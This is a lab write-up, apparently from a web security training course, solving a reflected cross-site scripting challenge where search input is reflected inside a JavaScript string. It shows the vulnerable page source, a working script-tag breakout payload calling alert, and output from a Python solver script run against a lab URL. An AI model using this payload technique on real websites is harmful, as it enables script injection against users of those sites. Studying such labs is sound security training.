# Lab: Reflected XSS into a JavaScript string with single quote and backslash escaped

### Instructions

This lab contains a reflected cross-site scripting vulnerability in the search query tracking functionality. The reflection occurs inside a JavaScript string with single quotes and backslashes escaped.

To solve this lab, perform a cross-site scripting attack that breaks out of the JavaScript string and calls the `alert` function. 

### Solution

Searching for `test` we see our search string is places in single quotes.

Looking at the page source see:

```js
<script>
    var searchTerms = 'test';
    document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">');
</script>
```

Trying to trigger an alert with:

```html
<script>alert(1)</script>
```
Fails, but we get an error:

```
'; document.write(''); 
```

Let's try breaking out of the tag and then using our own alert:

```html
</script><script>alert(1)</script>
```

This triggers an alert, which marks the lab as solved.

### Python Solution

See `xss_18.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Cross-Site_Scripting/XSS_18_reflected_xss_into_a_javascript_string_with_single_quote_and_backslash_escaped]
└─$ python xss_18.py https://0aba00c40433126a838f19e5004b00fe.web-security-academy.net/
[*] Performing XSS to trigger an alert
[+] Payload is: </script><script>alert(1)</script>
[+] Lab solved!
```